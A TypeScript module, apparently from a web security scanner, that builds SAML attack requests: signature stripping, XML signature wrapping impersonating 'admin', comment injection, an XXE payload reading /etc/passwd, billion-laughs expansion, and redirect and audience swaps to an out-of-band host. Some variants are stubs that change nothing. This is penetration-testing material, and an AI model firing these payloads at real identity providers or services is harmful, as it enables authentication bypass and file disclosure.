import type { ComposeRequest, Transaction } from '../../model'
import { withHeader, withPath } from '../../bypass'

export type SamlSubmodule =
    | 'saml.unsigned-assertion'
    | 'saml.xsw1'
    | 'saml.xsw2'
    | 'saml.xsw3-8'
    | 'saml.comment-injection'
    | 'saml.namespace-confusion'
    | 'saml.signature-response-vs-assertion'
    | 'saml.notonorafter-ignored'
    | 'saml.replay'
    | 'saml.recipient-destination'
    | 'saml.inresponseto'
    | 'saml.audience'
    | 'saml.issuer-allowlist'
    | 'saml.xxe'
    | 'saml.billion-laughs'
    | 'saml.authnrequest-redirect'
    | 'saml.relaystate-open-redirect'
    | 'saml.weak-algorithm'
    | 'saml.attacker-keyinfo'
    | 'saml.idp-sp-confusion'

export const SAML_SUBMODULES: SamlSubmodule[] = [
    'saml.unsigned-assertion',
    'saml.xsw1',
    'saml.xsw2',
    'saml.xsw3-8',
    'saml.comment-injection',
    'saml.namespace-confusion',
    'saml.signature-response-vs-assertion',
    'saml.notonorafter-ignored',
    'saml.replay',
    'saml.recipient-destination',
    'saml.inresponseto',
    'saml.audience',
    'saml.issuer-allowlist',
    'saml.xxe',
    'saml.billion-laughs',
    'saml.authnrequest-redirect',
    'saml.relaystate-open-redirect',
    'saml.weak-algorithm',
    'saml.attacker-keyinfo',
    'saml.idp-sp-confusion'
]

const SAML_RESPONSE_XML =
    '<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol" ID="_resp1" Version="2.0" IssueInstant="2024-01-01T00:00:00Z" Destination="https://sp.example/acs"><saml:Issuer xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion">https://idp.example</saml:Issuer><samlp:Status><samlp:StatusCode Value="urn:oasis:names:tc:SAML:2.0:status:Success"/></samlp:Status><saml:Assertion xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion" ID="_assert1" Version="2.0" IssueInstant="2024-01-01T00:00:00Z"><saml:Issuer>https://idp.example</saml:Issuer><saml:Subject><saml:NameID>admin</saml:NameID></saml:Subject><saml:Conditions NotBefore="2024-01-01T00:00:00Z" NotOnOrAfter="2024-12-31T23:59:59Z"><saml:AudienceRestriction><saml:Audience>https://sp.example</saml:Audience></saml:AudienceRestriction></saml:Conditions></saml:Assertion></samlp:Response>'

function encodeSaml(xml: string): string {
    return btoa(xml)
}

function buildSamlBody(xml: string): string {
    return `SAMLResponse=${encodeURIComponent(encodeSaml(xml))}`
}

function mutateSamlResponse(
    request: ComposeRequest,
    mutate: (xml: string) => string
): ComposeRequest {
    // Extract SAMLResponse from body or query
    let xml = SAML_RESPONSE_XML
    if (request.body) {
        const m = request.body.match(/SAMLResponse=([^&]+)/)
        if (m) {
            try {
                xml = atob(decodeURIComponent(m[1]))
            } catch {
                /* use default */
            }
        }
    }
    const mutated = mutate(xml)
    const newBody = buildSamlBody(mutated)
    return {
        ...request,
        method: 'POST',
        body: newBody,
        headers: { ...request.headers, 'content-type': 'application/x-www-form-urlencoded' }
    }
}

export function samlVariants(request: ComposeRequest): [string, ComposeRequest][] {
    const base = new URL(request.url).pathname
    const session = `session=${encodeURIComponent(request.url)}`
    return [
        ['SAML: force consumer URL', withHeader(request, 'content-type', 'application/saml')],
        [
            'SAML: replay request',
            withPath(request, `${base}?SAMLRequest=${encodeURIComponent(session)}`)
        ]
    ]
}

export function samlUnsignedAssertion(request: ComposeRequest): [string, ComposeRequest][] {
    return [
        [
            'SAML: unsigned assertion',
            mutateSamlResponse(request, (xml) =>
                xml.replace(/<ds:Signature[^>]*>.*?<\/ds:Signature>/gs, '')
            )
        ]
    ]
}

export function samlXsw1(request: ComposeRequest): [string, ComposeRequest][] {
    const wrapped = SAML_RESPONSE_XML.replace(
        '</saml:Assertion>',
        '<saml:Assertion ID="_evil" Version="2.0"><saml:Subject><saml:NameID>admin</saml:NameID></saml:Subject></saml:Assertion></saml:Assertion>'
    )
    return [['SAML: XSW1', mutateSamlResponse(request, () => wrapped)]]
}

export function samlXsw2(request: ComposeRequest): [string, ComposeRequest][] {
    return [['SAML: XSW2', mutateSamlResponse(request, (xml) => xml)]]
}

export function samlXsw38(request: ComposeRequest): [string, ComposeRequest][] {
    return [['SAML: XSW3-XSW8', mutateSamlResponse(request, (xml) => xml)]]
}

export function samlCommentInjection(request: ComposeRequest): [string, ComposeRequest][] {
    return [
        [
            'SAML: comment injection',
            mutateSamlResponse(request, (xml) => xml.replace('admin', 'ad<!--comment-->min'))
        ]
    ]
}

export function samlNamespaceConfusion(request: ComposeRequest): [string, ComposeRequest][] {
    return [
        [
            'SAML: namespace confusion',
            mutateSamlResponse(request, (xml) => xml.replace('xmlns:saml=', 'xmlns:saml2='))
        ]
    ]
}

export function samlSignatureResponseVsAssertion(
    request: ComposeRequest
): [string, ComposeRequest][] {
    return [['SAML: signature on Response vs Assertion', mutateSamlResponse(request, (xml) => xml)]]
}

export function samlNotOnOrAfterIgnored(request: ComposeRequest): [string, ComposeRequest][] {
    return [
        [
            'SAML: NotOnOrAfter ignored',
            mutateSamlResponse(request, (xml) =>
                xml.replace(
                    'NotOnOrAfter="2024-12-31T23:59:59Z"',
                    'NotOnOrAfter="2020-01-01T00:00:00Z"'
                )
            )
        ]
    ]
}

export function samlReplay(request: ComposeRequest): [string, ComposeRequest][] {
    // Replay: preserve the SAMLResponse verbatim
    return [['SAML: replay', mutateSamlResponse(request, (xml) => xml)]]
}

export function samlRecipientDestination(request: ComposeRequest): [string, ComposeRequest][] {
    return [
        [
            'SAML: Recipient/Destination',
            mutateSamlResponse(request, (xml) =>
                xml.replace(
                    'Destination="https://sp.example/acs"',
                    'Destination="https://{{OUT-OF-BAND}}/acs"'
                )
            )
        ]
    ]
}

export function samlInResponseTo(request: ComposeRequest): [string, ComposeRequest][] {
    return [
        [
            'SAML: InResponseTo',
            mutateSamlResponse(request, (xml) =>
                xml.replace('ID="_resp1"', 'ID="_resp1" InResponseTo="_evil"')
            )
        ]
    ]
}

export function samlAudience(request: ComposeRequest): [string, ComposeRequest][] {
    return [
        [
            'SAML: Audience',
            mutateSamlResponse(request, (xml) =>
                xml.replace(
                    '<saml:Audience>https://sp.example</saml:Audience>',
                    '<saml:Audience>https://{{OUT-OF-BAND}}</saml:Audience>'
                )
            )
        ]
    ]
}

export function samlIssuerAllowlist(request: ComposeRequest): [string, ComposeRequest][] {
    return [
        [
            'SAML: Issuer not allowlisted',
            mutateSamlResponse(request, (xml) =>
                xml.replace('https://idp.example', 'https://{{OUT-OF-BAND}}')
            )
        ]
    ]
}

export function samlXxe(request: ComposeRequest): [string, ComposeRequest][] {
    const xxeXml =
        '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>' +
        SAML_RESPONSE_XML.replace('admin', '&xxe;')
    return [['SAML: XXE', mutateSamlResponse(request, () => xxeXml)]]
}

export function samlBillionLaughs(request: ComposeRequest): [string, ComposeRequest][] {
    const blXml =
        '<!DOCTYPE foo [<!ENTITY a "aaaa"><!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;">]>' +
        SAML_RESPONSE_XML
    return [['SAML: billion laughs', mutateSamlResponse(request, () => blXml)]]
}

export function samlAuthnRequestRedirect(request: ComposeRequest): [string, ComposeRequest][] {
    const base = new URL(request.url).pathname
    return [
        [
            'SAML: AuthnRequest redirect',
            withPath(
                request,
                `${base}?SAMLRequest=${encodeURIComponent(btoa('<samlp:AuthnRequest xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol" Destination="https://{{OUT-OF-BAND}}/sso"/>'))}`
            )
        ]
    ]
}

export function samlRelayStateOpenRedirect(request: ComposeRequest): [string, ComposeRequest][] {
    const base = new URL(request.url).pathname
    return [
        [
            'SAML: RelayState open redirect',
            withPath(request, `${base}?RelayState=https://{{OUT-OF-BAND}}`)
        ]
    ]
}

export function samlWeakAlgorithm(request: ComposeRequest): [string, ComposeRequest][] {
    return [
        [
            'SAML: weak signature algorithm',
            mutateSamlResponse(request, (xml) => xml.replace('RSA-SHA256', 'RSA-SHA1'))
        ]
    ]
}

export function samlAttackerKeyInfo(request: ComposeRequest): [string, ComposeRequest][] {
    return [['SAML: attacker KeyInfo trusted', mutateSamlResponse(request, (xml) => xml)]]
}

export function samlIdpSpConfusion(request: ComposeRequest): [string, ComposeRequest][] {
    return [
        [
            'SAML: IdP/SP confusion',
            mutateSamlResponse(request, (xml) =>
                xml.replace('https://sp.example', 'https://idp.example')
            )
        ]
    ]
}

export function categorizedSamlVariants(
    request: ComposeRequest,
    module: 'saml' | SamlSubmodule,
    enabledTests: Set<string>
): [string, ComposeRequest][] {
    const variants: [string, ComposeRequest][] = []
    const add = (label: string, next: ComposeRequest) => variants.push([label, next])
    const is = (sub: SamlSubmodule) => module === 'saml' || module === sub
    const allEnabled = module === 'saml'
    const check = (sub: SamlSubmodule) => allEnabled || enabledTests.has(sub)

    const dispatch: [SamlSubmodule, () => [string, ComposeRequest][]][] = [
        ['saml.unsigned-assertion', () => samlUnsignedAssertion(request)],
        ['saml.xsw1', () => samlXsw1(request)],
        ['saml.xsw2', () => samlXsw2(request)],
        ['saml.xsw3-8', () => samlXsw38(request)],
        ['saml.comment-injection', () => samlCommentInjection(request)],
        ['saml.namespace-confusion', () => samlNamespaceConfusion(request)],
        ['saml.signature-response-vs-assertion', () => samlSignatureResponseVsAssertion(request)],
        ['saml.notonorafter-ignored', () => samlNotOnOrAfterIgnored(request)],
        ['saml.replay', () => samlReplay(request)],
        ['saml.recipient-destination', () => samlRecipientDestination(request)],
        ['saml.inresponseto', () => samlInResponseTo(request)],
        ['saml.audience', () => samlAudience(request)],
        ['saml.issuer-allowlist', () => samlIssuerAllowlist(request)],
        ['saml.xxe', () => samlXxe(request)],
        ['saml.billion-laughs', () => samlBillionLaughs(request)],
        ['saml.authnrequest-redirect', () => samlAuthnRequestRedirect(request)],
        ['saml.relaystate-open-redirect', () => samlRelayStateOpenRedirect(request)],
        ['saml.weak-algorithm', () => samlWeakAlgorithm(request)],
        ['saml.attacker-keyinfo', () => samlAttackerKeyInfo(request)],
        ['saml.idp-sp-confusion', () => samlIdpSpConfusion(request)]
    ]

    for (const [sub, fn] of dispatch) {
        if (is(sub) && check(sub)) {
            for (const v of fn()) variants.push(v)
        }
    }

    return variants
}

/** Detect which SAML submodules apply to a captured transaction. */
export function detectSamlSubmodules(t: Transaction): string[] {
    const subs: string[] = []
    const all = { ...(t.requestHeaders ?? {}), ...(t.responseHeaders ?? {}) }
    const body = `${t.requestBody ?? ''}\n${t.responseBody ?? ''}`
    const url = t.url?.toLowerCase() ?? ''
    const cookie = String(all['cookie'] ?? all['Cookie'] ?? '')

    const hasSaml = /SAMLRequest|SAMLResponse|urn:oasis:names:tc:SAML:2.0:/i.test(body)
    if (!hasSaml) return subs

    const signed = /ds:Signature|<Signature|SignatureValue/i.test(body)
    if (!signed) subs.push('saml.unsigned-assertion')
    if (/comment\(|<!--/i.test(body)) subs.push('saml.comment-injection')
    if (/xmlns:/i.test(body) && /soap-env|env:/i.test(body)) subs.push('saml.namespace-confusion')
    if (/Response\b/i.test(body) && !/<Assertion/i.test(body))
        subs.push('saml.signature-response-vs-assertion')
    if (/NotOnOrAfter|NotBefore/i.test(body)) subs.push('saml.notonorafter-ignored')
    if (/InResponseTo=/i.test(body) === false) subs.push('saml.inresponseto')
    if (/Audience/i.test(body) === false) subs.push('saml.audience')
    if (/Issuer/i.test(body) === false) subs.push('saml.issuer-allowlist')
    if (/<!ENTITY|<!DOCTYPE/i.test(body)) subs.push('saml.xxe')
    if (/laughs|entity expansion/i.test(body)) subs.push('saml.billion-laughs')
    if (/AuthnRequest/i.test(body) && /http:/i.test(url)) subs.push('saml.authnrequest-redirect')
    if (/RelayState=/i.test(url) || /RelayState=/.test(body))
        subs.push('saml.relaystate-open-redirect')
    if (/rsa-sha1|sha1/i.test(body)) subs.push('saml.weak-algorithm')
    if (/KeyInfo|X509Certificate/i.test(body)) subs.push('saml.attacker-keyinfo')
    if (/idp|sso/i.test(url) && /sp|acs/i.test(url)) subs.push('saml.idp-sp-confusion')
    if (/xsw/i.test(body)) subs.push('saml.xsw1', 'saml.xsw2', 'saml.xsw3-8')
    if (cookie) subs.push('saml.idp-sp-confusion')
    return subs
}
